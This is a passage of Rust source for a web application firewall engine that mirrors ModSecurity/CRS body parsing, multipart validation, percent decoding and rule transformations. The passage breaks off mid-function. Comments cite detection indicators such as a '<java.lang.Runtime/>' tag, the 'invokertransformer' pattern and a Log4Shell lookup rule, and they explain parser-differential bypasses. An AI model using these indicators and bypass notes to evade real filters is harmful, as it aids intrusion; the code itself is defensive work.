    /// `+`-decoded.  A multipart envelope is reduced first to its text and the
    /// parts that are *parameters*, file contents left out (see
    /// [`multipart`] for why); one that has yielded no part yet is decoded as
    /// a body no processor parsed.
    /// Per-parameter `ARGS_POST` members come from [`Self::args_post`].
    body: Cow<'a, str>,
    /// `true` when the request body is `application/x-www-form-urlencoded`, so
    /// [`Self::args_post`] can split it and the whole-`body` surface must stand
    /// aside for the fields that read `ARGS_POST` (see
    /// [`Self::body_surface_applies`]).
    body_is_form: bool,
    /// `true` when the body has no `Content-Type` and is text (B-undeclared):
    /// no processor claims it upstream, which leaves it to `REQUEST_BODY`
    /// only, and the rules that read just parameters, headers and cookies —
    /// CRS-944150's `Log4Shell` lookup among them — never saw it. Such a body
    /// is read as one anonymous `ARGS_POST` member as well, unless a JSON
    /// document opened in it. In the body phase the engine decides it from
    /// the request's body class ([`body_processors::StructuredWindow::undeclared_text`]),
    /// so an opaque (binary) body stays out; a caller without request state
    /// uses the same test on its one buffer: an untyped body other than a
    /// `POST`'s is binary when it holds a NUL byte.
    undeclared_text: bool,
    /// Set when [`Self::args_post`] read the body as that anonymous member.
    body_member: Cell<bool>,
    /// `XML:/*` and `XML://@*`, from the XML body processor.
    ///
    /// Built on first use and empty for every content type upstream would not
    /// have handed to that processor, which is the whole point of the surface:
    /// a JSON or plain-text body populates no `XML:` variable upstream and
    /// populates none here. Paired with
    /// [`body_processors::StructuredWindow::xml_parsed`].
    xml: OnceCell<(body_processors::XmlBody, bool)>,
    /// `ARGS_GET` / `ARGS_GET_NAMES`, split from the **raw** query string and
    /// then decoded member by member, plus the JSON-unescaped copies
    /// ([`ArgList`]).  Built on first use: a rule set with no argument rules
    /// never pays for it.
    args_get: OnceCell<ArgList>,
    /// `ARGS_POST` / `ARGS_POST_NAMES`, from whichever body processor upstream
    /// would have selected: the urlencoded split, the non-file parts of a
    /// multipart envelope, or the flattened leaves of a JSON document, plus
    /// the JSON-unescaped copies ([`ArgList`]).  Empty for a body none of them
    /// claims, which upstream leaves to `REQUEST_BODY`. A multipart envelope's
    /// members are moved in when the view is built.
    args_post: OnceCell<ArgList>,
    /// The JSON-unescaped copies of the `REQUEST_COOKIES` values that hold a
    /// backslash escape (B60), and the values as Python frameworks read them
    /// (B107, [`super::cookie_unquote::cookie_copies`]), read after the cookie
    /// values themselves ([`Self::request_cookies`]). Owned here so each copy
    /// keeps one address for the view's life, as [`Self::memo`] requires.
    cookie_copies: OnceCell<Vec<String>>,
    /// The `multipart/form-data` envelope of this buffer, backing `FILES` /
    /// `FILES_NAMES` / `MULTIPART_PART_HEADERS`; its `REQUEST_BODY` text and
    /// `ARGS_POST` members are moved out into [`Self::body`] and
    /// [`Self::args_post`].
    ///
    /// `None` when the request is not multipart at all, and when its
    /// `Content-Type` does not pin the boundary down (see
    /// [`Self::multipart_error`]). In the body phase it is the multipart
    /// scanner's output for this window; elsewhere the buffer is read whole.
    ///
    /// Owned by the view rather than re-derived for every rule because of
    /// [`Self::memo`]: a lossy decode of a name that is not UTF-8 allocates,
    /// and a value dropped after one rule could hand its address to the next
    /// value decoded, which would then inherit the first one's memo entry.
    /// Each value keeps one address for the view's life.
    multipart: Option<MultipartWindow>,
    /// Why this request's multipart body fails strict validation, if it does,
    /// and the body byte that decided it when the body did; see
    /// [`multipart_envelope`]. The request phase refuses it before any rule
    /// runs.
    multipart_error: Option<(StrictError, Option<u64>)>,
    /// `(chain id, value address, value length)` → what that chain made of that
    /// value, for the current request.
    ///
    /// Two hundred-odd rules read the same handful of surfaces through 39
    /// distinct chains, so without this the same `t:lowercase` of the same 2 KB
    /// query runs 35 times.  Keying on the address is sound only for values
    /// that live for the whole request — the surfaces owned by this view
    /// (including the materialised multipart collections) and the
    /// header/cookie text owned by the context — because two such values alive
    /// at once cannot share an address. A temporary can: once it is freed the
    /// allocator may hand its address to the next one of the same size. Owned
    /// scalar values are therefore tested under [`Self::unmemoised`], and chain
    /// links transform short-lived temporaries and take the uncached path.
    memo: RefCell<TransformMemo>,
    /// [`Self::memo`] for the `multiMatch` conditions, which test every form a
    /// chain passes through rather than the last one; same key, same
    /// soundness argument. Kept apart so a rule without `multiMatch` reads and
    /// stores exactly what it did before.
    stages_memo: RefCell<StagesMemo>,
    /// Set while a value that is borrowed from neither the request nor this
    /// view is being tested; [`Self::transformed`] and [`Self::stages`] then
    /// bypass their memos.
    memo_bypass: Cell<bool>,
    /// The structured-body scanner's output for this body window, when the
    /// engine's body phase supplied one. `None` everywhere else (header
    /// phase, response phase, direct callers), which parse the preview once.
    structured: Option<WindowMembers>,
}

/// One body window's structured members, moved into [`RequestView::args_post`]
/// and [`RequestView::xml`] on first use instead of being copied.
struct WindowMembers {
    args: Cell<Vec<(String, String)>>,
    xml: Cell<Option<body_processors::XmlBody>>,
    xml_parsed: bool,
}

impl<'a> RequestView<'a> {
    fn new(ctx: &'a RequestCtx) -> Self {
        Self::in_body(ctx, None)
    }

    /// The view of a request whose body buffer is `window` of the request
    /// body; `None` is a buffer that is not a window and starts the body.
    fn in_body(ctx: &'a RequestCtx, window: Option<BodyWindow>) -> Self {
        Self::with_window(ctx, None, window)
    }

    /// The body-phase view of one window: `ARGS_POST`, `XML:` and the
    /// multipart surfaces come from the streaming scanners, which carry state
    /// across windows, rather than from a parse of this window alone (`None`
    /// parses the buffer on its own). `at` places the window in the body.
    fn with_window(
        ctx: &'a RequestCtx,
        window: Option<body_processors::StructuredWindow>,
        at: Option<BodyWindow>,
    ) -> Self {
        let content_type = ctx.headers.get("content-type").map(String::as_str);
        let undeclared_text = window.as_ref().map_or_else(
            || {
                content_type.is_none_or(|value| body_processors::media_type(value).is_empty())
                    && (super::body_policy::is_post(&ctx.method) || !ctx.body_preview.contains(&0))
            },
            |window| window.undeclared_text,
        );
        let (scanned, structured) = window.map_or((None, None), |window| {
            let members = WindowMembers {
                args: Cell::new(window.args),
                xml: Cell::new(window.xml),
                xml_parsed: window.xml_parsed,
            };
            (window.multipart, Some(members))
        });
        let (mut multipart, multipart_error) = multipart_envelope(ctx, content_type, scanned, at);
        // A multipart envelope is not `ARGS`, and a file part inside one is not
        // `ARGS` even by approximation; see [`multipart`].
        //
        // An envelope that has yielded no part is the case that must *not* be
        // reduced to its parts: its bytes are preamble, the scanner's text of
        // them is the whole buffer, and it is decoded as a body no processor
        // parsed. Hiding it would be a bypass, not a parse result.
        let args_post = OnceCell::new();
        let body = match &mut multipart {
            Some(envelope) => {
                let members = mem::take(&mut envelope.args);
                let _ = args_post.set(ArgList::new(
                    members.into_iter().map(|(name, value)| Arg { name, value }).collect(),
                ));
                let text = mem::take(&mut envelope.body);
                if envelope.partless {
                    // Not a rule hit and not an error: it is recorded because
                    // "the parts a rule saw are not the parts the origin will
                    // see" is the one thing an operator chasing either a
                    // bypass or a false positive on an upload needs first.
                    debug!(req_id = %ctx.req_id, "multipart/form-data body has yielded no part");
                    Cow::Owned(percent_decoded(&text, Plus::IsSpace).unwrap_or(text))
                } else {
                    Cow::Owned(text)
                }
            }
            None => match String::from_utf8_lossy(&ctx.body_preview) {
                Cow::Borrowed(text) => percent_decode(text, Plus::IsSpace),
                Cow::Owned(text) => Cow::Owned(percent_decoded(&text, Plus::IsSpace).unwrap_or(text)),
            },
        };
        Self {
            ctx,
            response: None,
            path: percent_decode(&ctx.path, Plus::IsLiteral),
            query: percent_decode(&ctx.query, Plus::IsSpace),
            uri_raw: uri_raw(ctx),
            body,
            body_is_form: is_form_urlencoded(content_type),
            undeclared_text,
            body_member: Cell::new(false),
            xml: OnceCell::new(),
            args_get: OnceCell::new(),
            args_post,
            cookie_copies: OnceCell::new(),
            multipart,
            multipart_error,
            memo: RefCell::new(TransformMemo::new()),
            stages_memo: RefCell::new(StagesMemo::new()),
            memo_bypass: Cell::new(false),
            structured,
        }
    }

    /// The XML body processor's output, parsed at most once per request and
    /// only for a `Content-Type` upstream would have routed to it.
    fn xml(&self) -> &body_processors::XmlBody {
        &self.xml_state().0
    }

    /// Whether the XML body processor parsed this body cleanly (see
    /// [`body_processors::StructuredWindow::xml_parsed`]).
    fn xml_parsed(&self) -> bool {
        self.xml_state().1
    }

    fn xml_state(&self) -> &(body_processors::XmlBody, bool) {
        self.xml.get_or_init(|| {
            if let Some(window) = &self.structured {
                return (window.xml.take().unwrap_or_default(), window.xml_parsed);
            }
            let content_type = self.ctx.headers.get("content-type").map(String::as_str);
            let whole = body_processors::scan_whole(content_type, &self.ctx.body_preview);
            (whole.xml.unwrap_or_default(), whole.xml_parsed)
        })
    }

    /// `FILES`: the file name of every `multipart/form-data` file part.
    fn multipart_files(&self) -> &[String] {
        self.multipart
            .as_ref()
            .map_or(&[], |envelope| envelope.files.as_slice())
    }

    /// `FILES_NAMES`: the form field name of every file part.
    fn multipart_files_names(&self) -> &[String] {
        self.multipart
            .as_ref()
            .map_or(&[], |envelope| envelope.files_names.as_slice())
    }

    /// `MULTIPART_PART_HEADERS`: every part's header lines, one value per line.
    fn multipart_part_headers(&self) -> &[String] {
        self.multipart
            .as_ref()
            .map_or(&[], |envelope| envelope.part_headers.as_slice())
    }

    /// The same view, plus the response surfaces of `response`.
    ///
    /// The request half is built exactly as the request phase built it, so a
    /// response rule that also reads a request variable sees the identical
    /// normalisation — that is the whole reason [`ResponseCtx`] owns its
    /// `RequestCtx`.
    fn for_response(response: &'a ResponseCtx) -> Self {
        let mut view = Self::new(&response.request);
        view.response = Some(ResponseSurfaces {
            status: response.status.to_string(),
            body: String::from_utf8_lossy(&response.body_preview),
        });
        view
    }

    /// `ARGS_GET`: the query string's parameters, split then decoded, then
    /// their JSON-unescaped copies ([`ArgList`]).
    ///
    /// A head surface: the copies are a function of the query alone, so the
    /// head memo ([`CrsHeadMemo`]) has the rules read them once per request.
    fn args_get(&self) -> &ArgList {
        self.args_get.get_or_init(|| ArgList::new(decode_args(&self.ctx.query)))
    }

    /// `REQUEST_COOKIES`: every cookie value, raw, then the JSON-unescaped
    /// copies of those that hold an escape and the values as Python
    /// frameworks read them ([`super::cookie_unquote::cookie_copies`]).
    ///
    /// A head surface, read once per request under the head memo like
    /// [`Self::args_get`].
    fn request_cookies(&self) -> impl Iterator<Item = &str> {
        let copies = self.cookie_copies.get_or_init(|| {
            self.ctx.headers.get("cookie").map_or_else(Vec::new, |header| {
                super::cookie_unquote::cookie_copies(header, cookie_json_unescaped)
            })
        });
        cookie_values(self.ctx).chain(copies.iter().map(String::as_str))
    }

    /// `ARGS_POST`: the body's parameters, as the body processor upstream would
    /// have selected produces them.
    ///
    /// Three processors populate this collection upstream and all three do so
    /// here — see [`body_processors`] for the selection table. A
    /// `multipart/form-data` body is never also anything else. The JSON
    /// processor reads what its `Content-Type` routes to it and, wider than
    /// upstream, any unclaimed or urlencoded body whose first byte opens a JSON
    /// document, because origins that decode JSON whatever the header says
    /// exist; an urlencoded body of that shape gets both processors.
    ///
    /// A body no processor claims contributes nothing here, which is exactly
    /// when upstream's CRS-901340 forces `REQUEST_BODY` instead — the surface
    /// [`Self::body`] carries — except a body with no `Content-Type` at all
    /// that is text: it is one anonymous member ([`Self::undeclared_text`]).
    ///
    /// Every processor's members are followed by their JSON-unescaped copies
    /// ([`ArgList`]).
    fn args_post(&self) -> &ArgList {
        self.args_post.get_or_init(|| {
            let mut args = if self.body_is_form {
                decode_args(&String::from_utf8_lossy(&self.ctx.body_preview))
            } else {
                Vec::new()
            };
            // A JSON body, routed by its type or sniffed by its first byte. An
            // urlencoded body that is really JSON gets both processors.
            args.extend(self.json_members().into_iter().map(|(name, value)| Arg { name, value }));
            // An untyped text body no processor claimed: one anonymous member,
            // decoded as `REQUEST_BODY` is. A name would put its line breaks
            // in `ARGS_NAMES`, where CRS-921150 reads them as header
            // injection.
            if self.undeclared_text && args.is_empty() && !self.body.is_empty() {
                args.push(Arg {
                    name: String::new(),
                    value: self.body.clone().into_owned(),
                });
                self.body_member.set(true);
            }
            ArgList::new(args)
        })
    }

    /// The JSON scanner's members: this window's in the body phase, otherwise
    /// those of the scanner fed the whole preview at once.
    fn json_members(&self) -> Vec<(String, String)> {
        if let Some(window) = &self.structured {
            return window.args.take();
        }
        let content_type = self.ctx.headers.get("content-type").map(String::as_str);
        body_processors::scan_whole(content_type, &self.ctx.body_preview).args
    }

    /// Whether the decoded path is *plain* in the sense of upstream rule
    /// 941010: every byte is in `@validateByteRange
    /// 20,45-47,48-57,65-90,95,97-122` (0x14, `-./`, digits, letters, `_`).
    /// Such a path is no target of the [`Surfaces::PATH_XSS`] rules. The
    /// range is upstream's as written, `20` (0x14, not a space) included.
    fn path_is_plain(&self) -> bool {
        self.path
            .bytes()
            .all(|b| matches!(b, 0x14 | b'-' | b'.' | b'/' | b'0'..=b'9' | b'A'..=b'Z' | b'_' | b'a'..=b'z'))
    }

    /// Whether the whole-`body` surface contributes a value for the field
    /// described by `surfaces`.
    ///
    /// It normally does.  The one exception is a **urlencoded body read by a
    /// field that also names `ARGS_POST`**: the parameter members already carry
    /// every byte of that body, and handing the same bytes over a second time
    /// as one blob re-creates exactly the cross-parameter matching this whole
    /// change removes — a `tab=tab` form post would satisfy CRS-942130's
    /// `word = word` tautology test through the blob while the split members
    /// correctly do not.
    ///
    /// The exception is deliberately **not** extended to the JSON and multipart
    /// processors, even though they now populate `ARGS_POST` too. After the
    /// `XML:/*` mis-mapping was undone, the only rules still carrying the
    /// `body` bit are the thirteen that name `REQUEST_BODY` upstream plus the
    /// handful whose variable list really is the whole request (`all`), and
    /// narrowing what *those* see is a separate decision with its own
    /// evidence — not a side effect of fixing the XML surface.
    ///
    /// An untyped text body read as one anonymous `ARGS_POST` member
    /// ([`Self::undeclared_text`]) stands aside the same way: the member is
    /// the same decoded text.
    ///
    /// So does a body the XML processor parsed cleanly, for a field that also
    /// names `XML:/*` or `XML://@*` (B04): upstream leaves `REQUEST_BODY`
    /// empty for every body rule 200000 hands to that processor, and the XML
    /// surfaces already carry its text and attribute values. Read as one
    /// blob, the body also exposed element and attribute *names*, which is
    /// how `<java.lang.Runtime/>` as a tag name tripped CRS-944100. A body
    /// sniffed as XML, one with a second reading and one that met an
    /// uninspectable condition keep the blob, as do the fields without an
    /// XML surface (CRS-920/931 read `REQUEST_BODY` alone).
    fn body_surface_applies(&self, surfaces: Surfaces) -> bool {
        if !surfaces.has(Surfaces::BODY) {
            return false;
        }
        if surfaces.has(Surfaces::XML_TEXT | Surfaces::XML_ATTRS) && !self.body.is_empty() && self.xml_parsed() {
            return false;
        }
        if !surfaces.has(Surfaces::ARGS_POST) || !(self.body_is_form || self.undeclared_text) {
            return true;
        }
        if self.body_is_form {
            return false;
        }
        // Whether the member was added is known once the members are built.
        let _ = self.args_post();
        !self.body_member.get()
    }

    /// `value` with `chain` applied, reusing this request's earlier answer for
    /// the same chain and the same value.
    ///
    /// `None` means the chain left the value alone, which is the answer for an
    /// identity chain and for the many chains that are no-ops on ordinary
    /// traffic — the caller then matches against `value` itself and nothing is
    /// allocated at all.
    ///
    /// The memo is keyed on the value's address, so it is consulted only for
    /// values that keep that address for the whole request; a temporary is
    /// tested under [`Self::unmemoised`] and always transformed afresh.
    fn transformed(&self, chain: &TransformChain, value: &str) -> Option<Rc<str>> {
        if chain.is_identity() {
            return None;
        }
        if chain.id == TransformChain::UNINTERNED || self.memo_bypass.get() {
            return chain.apply(value).map(Rc::from);
        }
        let key = (chain.id, value.as_ptr() as usize, value.len());
        if let Some(hit) = self.memo.borrow().get(&key) {
            return hit.clone();
        }
        let produced = chain.apply(value).map(Rc::from);
        self.memo.borrow_mut().insert(key, produced.clone());
        produced
    }

    /// Every form `chain` gives `value` on the way ([`TransformChain::stages`]),
    /// reusing this request's earlier answer for the same chain and value.
    /// `None` when no step changed it, which is the answer for an identity
    /// chain and costs no allocation.
    ///
    /// Memoised under the same rules as [`Self::transformed`].
    fn stages(&self, chain: &TransformChain, value: &str) -> Option<Rc<[String]>> {
        if chain.is_identity() {
            return None;
        }
        let compute = || {
            let stages = chain.stages(value);
            (!stages.is_empty()).then(|| Rc::from(stages))
        };
        if chain.id == TransformChain::UNINTERNED || self.memo_bypass.get() {
            return compute();
        }
        let key = (chain.id, value.as_ptr() as usize, value.len());
        if let Some(hit) = self.stages_memo.borrow().get(&key) {
            return hit.clone();
        }
        let produced = compute();
        self.stages_memo.borrow_mut().insert(key, produced.clone());
        produced
    }

    /// Run `test` on a value that is borrowed from neither the request nor this
    /// view, with the memo out of reach.
    ///
    /// Such a value is freed when the caller is done with it, and its address
    /// can come back for the next temporary of the same size: keyed on that
    /// address, the next value would read this one's memo entry.
    fn unmemoised<R>(&self, test: impl FnOnce() -> R) -> R {
        let outer = self.memo_bypass.replace(true);
        let result = test();
        self.memo_bypass.set(outer);
        result
    }
}

/// Rule id of the strict multipart refusal. It echoes `ModSecurity` rule
/// 200003 (`MULTIPART_STRICT_ERROR`), whose role it takes, next to the
/// structured-body refusal `BODY-200002`.
const MULTIPART_STRICT_RULE_ID: &str = "BODY-200003";

/// The `ModSecurity` rule id the strict multipart refusal is logged under in
/// the rule-hit audit log.
const MULTIPART_STRICT_CRS_ID: u32 = 200_003;

/// Name of the strict multipart refusal.
const MULTIPART_STRICT_RULE_NAME: &str = "Multipart request body failed strict validation";

/// The request's `multipart/*` envelope, read with the boundary its
/// `Content-Type` declares, and the strict-validation error it fails, if any,
/// with the body byte that decided it.
///
/// `scanned` is the body-phase scanner's output for this window, which
/// carried the parse across the windows before it; without it the buffer is
/// read on its own ([`multipart::parse_buffer`]).
///
/// Whether the buffer fails is [`multipart::strict_refusal`]'s decision,
/// the one a host without the CRS takes in the engine's charset floor (B61
/// I6): only a buffer that carries body bytes can fail; a header-level
/// error fails any window that shows body bytes; a body-level error (see
/// [`multipart::MultipartScanner`]) is reported once, by the window that
/// found it, and the scanner reads the rest of the body raw; and a `log_only`
/// host logs each error once per request.
///
/// [`StrictError::NoParts`] has one more source: a buffer that starts the
/// body and ends before any part opened. `window` is `None` (not a window, so
/// the body from its first byte) or sits at offset 0, whatever the declared
/// length, chunked included. A later window legitimately holds no delimiter
/// line — the middle of a large upload — so it is never refused for that.
/// The gateway's first window is the whole body or a full window (64 KiB as
/// shipped), and a conforming client's first delimiter line opens the body.
/// An operator who sets `PRXWAF_BODY_INSPECT_MAX_BYTES` below that, with
/// `PRXWAF_BODY_INSPECT_OVERFLOW=log`, shortens the first window: a benign
/// upload whose first part header block does not complete within it is
/// refused for this too. A retried request is inspected again from offset 0,
/// which restarts the scanner, so the retry is decided afresh.
fn multipart_envelope(
    ctx: &RequestCtx,
    content_type: Option<&str>,
    scanned: Option<MultipartWindow>,
    window: Option<BodyWindow>,
) -> (Option<MultipartWindow>, Option<(StrictError, Option<u64>)>) {
    let Some(content_type) = content_type else {
        return (None, None);
    };
    let buffer = multipart::StrictBuffer {
        len: u64::try_from(ctx.body_preview.len()).unwrap_or(u64::MAX),
        window: window.map(|window| window.offset),
        log_only: ctx.host_config.log_only_mode,
    };
    let (envelope, scan) = match multipart::boundary(content_type) {
        Boundary::NotMultipart => return (None, None),
        Boundary::Strict(error) => (None, multipart::EnvelopeScan::Refused(error)),
        Boundary::Declared(boundary) => {
            let envelope = scanned.unwrap_or_else(|| {
                multipart::parse_buffer(&ctx.body_preview, boundary, content_type, buffer.starts_body())
            });
            let scan = multipart::EnvelopeScan::of(&envelope);
            (Some(envelope), scan)
        }
    };
    (envelope, multipart::strict_refusal(content_type, scan, buffer))
}

/// The security-event record of a strict multipart refusal; `at` is the body
/// byte that decided it, when the body did.
pub(crate) fn multipart_strict_detection(ctx: &RequestCtx, (error, at): (StrictError, Option<u64>)) -> DetectionResult {
    debug!(
        req_id = %ctx.req_id,
        reason = error.label(),
        offset = at,
        "multipart request body failed strict validation"
    );
    let at = at.map_or_else(String::new, |at| format!(" at byte {at}"));
    DetectionResult {
        rule_id: Some(MULTIPART_STRICT_RULE_ID.to_owned()),
        rule_name: MULTIPART_STRICT_RULE_NAME.to_owned(),
        phase: Phase::Owasp,
        detail: format!(
            "multipart request body failed strict validation ({}){at}: the parts inspected \
             would not be the parts the origin parses",
            error.label()
        ),
    }
}

/// Whether `+` decodes to a space on the surface being decoded.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Plus {
    /// Form encoding (query string, urlencoded body).
    IsSpace,
    /// Path components, where `+` is an ordinary character.
    IsLiteral,
}

/// `true` when `bytes` holds `first` or `second`, scanned a word at a time.
///
/// Every transformation is fronted by a "can this possibly change anything"
/// test, and on a clean request that test *is* the cost: 133 of the shipped
/// conditions carry `t:urlDecodeUni` and each one asks whether a 2 KB query
/// holds a `%`.  A plain `bytes().any(..)` loop measured ~125 us per pass on
/// that input — more than the CRS regexes the guard exists to skip.
///
/// Pass the same byte twice to look for one marker.
fn contains_marker(bytes: &[u8], first: u8, second: u8) -> bool {
    /// `0x01` in every byte lane.
    const ONES: u64 = u64::from_ne_bytes([0x01; 8]);
    /// `0x80` in every byte lane.
    const HIGHS: u64 = u64::from_ne_bytes([0x80; 8]);

    /// `true` when any byte lane of `word` is zero.
    ///
    /// Borrowing a `1` out of the lane above sets that lane's high bit exactly
    /// when the lane was zero; `& !word` discards lanes that were already
    /// >= 0x80 and merely borrowed.  Exact — no false positives.
    const fn has_zero_lane(word: u64) -> bool {
        word.wrapping_sub(ONES) & !word & HIGHS != 0
    }

    let firsts = u64::from_ne_bytes([first; 8]);
    let seconds = u64::from_ne_bytes([second; 8]);
    let (chunks, remainder) = bytes.as_chunks::<8>();
    for lanes in chunks {
        let word = u64::from_ne_bytes(*lanes);
        if has_zero_lane(word ^ firsts) || has_zero_lane(word ^ seconds) {
            return true;
        }
    }
    remainder.iter().any(|&b| b == first || b == second)
}

/// `true` when percent-decoding `bytes` could possibly change them.
///
/// `%` starts an escape and `+` is the form-encoded space; a value holding
/// neither is its own decoded form, so the caller can skip the decode and the
/// allocation it needs.
fn may_be_encoded(bytes: &[u8]) -> bool {
    contains_marker(bytes, b'%', b'+')
}

/// Percent-decode `input`, returning `None` when nothing changed.
///
/// Non-strict, as `ModSecurity`'s parser is: a `%` that does not introduce two
/// hex digits is kept verbatim rather than rejecting the request.
fn percent_decoded(input: &str, plus: Plus) -> Option<String> {
    let bytes = input.as_bytes();
    if !may_be_encoded(bytes) {
        return None;
    }
    let mut out: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut i = 0usize;
    while let Some(&b) = bytes.get(i) {
        if b == b'%'
            && let (Some(hi), Some(lo)) = (
                bytes.get(i + 1).copied().and_then(hex_value),
                bytes.get(i + 2).copied().and_then(hex_value),
            )
        {
            out.push(hi * 16 + lo);
            i += 3;
            continue;
        }
        if b == b'+' && plus == Plus::IsSpace {
            out.push(b' ');
        } else {
            out.push(b);
        }
        i += 1;
    }
    (out.as_slice() != bytes).then(|| String::from_utf8_lossy(&out).into_owned())
}

/// Percent-decode `input`, borrowing when nothing changed.
fn percent_decode(input: &str, plus: Plus) -> Cow<'_, str> {
    percent_decoded(input, plus).map_or(Cow::Borrowed(input), Cow::Owned)
}

/// Numeric value of one ASCII hex digit.
const fn hex_value(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

// ── ModSecurity transformations ───────────────────────────────────────────────

/// One `ModSecurity` `t:` transformation.
///
/// A CRS pattern is written against the *output* of the rule's transformation
/// chain, so the chain is part of the rule, not an optimisation: CRS-944120's
/// pattern is `invokertransformer` in lower case and only ever matches real
/// traffic because `t:lowercase` ran first, while CRS-920230's `%[0-9a-fA-F]{2}`
/// only means "double encoding" because *no* transformation ran.  A
/// transformation this engine cannot perform therefore rejects the rule
/// ([`RejectReason::UnsupportedTransformation`]) rather than being skipped.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
enum Transform {
    Lowercase,
    UrlDecodeUni,
    HtmlEntityDecode,
    JsDecode,
    CssDecode,
    EscapeSeqDecode,
    Utf8ToUnicode,
    RemoveNulls,
    RemoveWhitespace,
    CompressWhitespace,
    ReplaceComments,
    RemoveCommentsChar,
    NormalizePath,
    NormalizePathWin,
    CmdLine,
    Base64Decode,
    Length,
}

/// Whitespace as `ModSecurity`'s whitespace transformations define it — the
/// ASCII set plus the Latin-1 non-breaking space.
const fn is_modsec_space(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\r' | 0x0b | 0x0c | 0xa0)
}

impl Transform {
    /// Resolve a `ModSecurity` transformation name.  Case-insensitive, as the
    /// `SecRule` parser is.
    fn parse(name: &str) -> Option<Self> {
        Some(match name.trim().to_ascii_lowercase().as_str() {
            // `t:none` clears the chain and is applied by the converter, so it
            // never reaches the engine as a step of its own.
            "lowercase" => Self::Lowercase,
            // `t:urlDecode` is `t:urlDecodeUni` minus the `%uXXXX` form.  CRS
            // v4.25.0 uses only the latter; the plain spelling is accepted so a
            // hand-written rule can ask for it, and resolves to the same step —
            // percent decoding is identical and no CRS pattern distinguishes a
            // value that had no `%uXXXX` in it to begin with.
            "urldecodeuni" | "urldecode" => Self::UrlDecodeUni,
            "htmlentitydecode" => Self::HtmlEntityDecode,
            "jsdecode" => Self::JsDecode,
            "cssdecode" => Self::CssDecode,
            "escapeseqdecode" => Self::EscapeSeqDecode,
            "utf8tounicode" => Self::Utf8ToUnicode,
            "removenulls" => Self::RemoveNulls,
            "removewhitespace" => Self::RemoveWhitespace,
            "compresswhitespace" => Self::CompressWhitespace,
            "replacecomments" => Self::ReplaceComments,
            "removecommentschar" => Self::RemoveCommentsChar,
            "normalizepath" => Self::NormalizePath,
            "normalizepathwin" => Self::NormalizePathWin,
            "cmdline" => Self::CmdLine,
            "base64decode" => Self::Base64Decode,
            "length" => Self::Length,
            _ => return None,
        })
    }

    /// Apply the transformation.  `None` means "output identical to input", so
    /// a chain of no-ops on ordinary traffic allocates nothing.
    ///
    /// Every step is guarded by the cheapest test that can prove it a no-op —
    /// `t:lowercase` on lower-case text, `t:urlDecodeUni` on a value with no
    /// escapes — because on a clean request that is what almost every step is,
    /// and a copy per rule per surface is exactly the cost this rewrite exists
    /// to remove.
    fn apply(self, input: &[u8]) -> Option<Vec<u8>> {
        match self {
            Self::Lowercase => input
                .iter()
                .any(u8::is_ascii_uppercase)
                .then(|| input.iter().map(u8::to_ascii_lowercase).collect::<Vec<u8>>()),
            Self::UrlDecodeUni => url_decode_uni(input),
            Self::HtmlEntityDecode => html_entity_decode(input),
            Self::JsDecode => js_decode(input),
            Self::CssDecode => css_decode(input),
            Self::EscapeSeqDecode => escape_seq_decode(input),
            Self::Utf8ToUnicode => utf8_to_unicode(input),
            Self::RemoveNulls => {
                contains_marker(input, 0, 0).then(|| input.iter().copied().filter(|b| *b != 0).collect::<Vec<u8>>())
            }
            Self::RemoveWhitespace => input.iter().any(|b| is_modsec_space(*b)).then(|| {
                input
                    .iter()
                    .copied()
                    .filter(|b| !is_modsec_space(*b))
                    .collect::<Vec<u8>>()
            }),
            Self::CompressWhitespace => input
                .iter()
                .any(|b| is_modsec_space(*b))
                .then(|| compress_whitespace(input))
                .filter(|out| out.as_slice() != input),
            Self::ReplaceComments => contains_marker(input, b'*', b'*')
                .then(|| replace_comments(input))
                .filter(|out| out.as_slice() != input),
            Self::RemoveCommentsChar => input
                .iter()
                .any(|b| matches!(b, b'/' | b'*' | b'-' | b'#' | b'<'))
                .then(|| remove_comments_char(input))
                .filter(|out| out.as_slice() != input),
            Self::NormalizePath => normalize_path(input, false),
            Self::NormalizePathWin => normalize_path(input, true),
            Self::CmdLine => changed(input, || cmd_line(input)),
            Self::Base64Decode => changed(input, || base64_decode(input)),
            // `t:length` replaces the value with its length; the only input it
            // leaves alone is one that already spells its own length.
            Self::Length => changed(input, || input.len().to_string().into_bytes()),
        }
    }
}

/// Value of up to three octal digits at `start`.
fn octal_value(input: &[u8], start: usize, digits: usize) -> u8 {
    let mut value: u32 = 0;
    for offset in 0..digits {
        let digit = input.get(start + offset).copied().unwrap_or(b'0');
        value = value * 8 + u32::from(digit.saturating_sub(b'0'));
    }
    #[allow(clippy::cast_possible_truncation)]
    let byte = (value & 0xff) as u8;
    byte
}

/// Run `build` and report the result only when it differs from `input`.
fn changed(input: &[u8], build: impl FnOnce() -> Vec<u8>) -> Option<Vec<u8>> {
    let out = build();
    (out.as_slice() != input).then_some(out)
}

/// `ModSecurity` `t:urlDecodeUni`: percent decoding plus the IIS `%uXXXX` form.
///
/// Non-strict: an escape that does not parse is copied through. `%uXXXX` keeps
/// the low byte, and a full-width ASCII code point (`U+FF01`..`U+FF5E`) folds to
/// its ASCII twin, both as `urldecode_uni_nonstrict` does.
fn url_decode_uni(input: &[u8]) -> Option<Vec<u8>> {
    if !may_be_encoded(input) {
        return None;
    }
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut i = 0usize;
    while let Some(&b) = input.get(i) {
        if b == b'%' {
            if matches!(input.get(i + 1), Some(b'u' | b'U')) {
                let digits = (input.get(i + 2), input.get(i + 3), input.get(i + 4), input.get(i + 5));
                if let (Some(&h3), Some(&h2), Some(&h1), Some(&h0)) = digits
                    && hex_value(h3).is_some()
                    && hex_value(h2).is_some()
                    && let (Some(hi), Some(lo)) = (hex_value(h1), hex_value(h0))
                {
                    let mut byte = hi * 16 + lo;
                    if byte > 0x00 && byte < 0x5f && h3.eq_ignore_ascii_case(&b'f') && h2.eq_ignore_ascii_case(&b'f') {
                        byte += 0x20;
                    }
                    out.push(byte);
                    i += 6;
                    continue;
                }
            } else if let (Some(hi), Some(lo)) = (
                input.get(i + 1).copied().and_then(hex_value),
                input.get(i + 2).copied().and_then(hex_value),
            ) {
                out.push(hi * 16 + lo);
                i += 3;
                continue;
            }
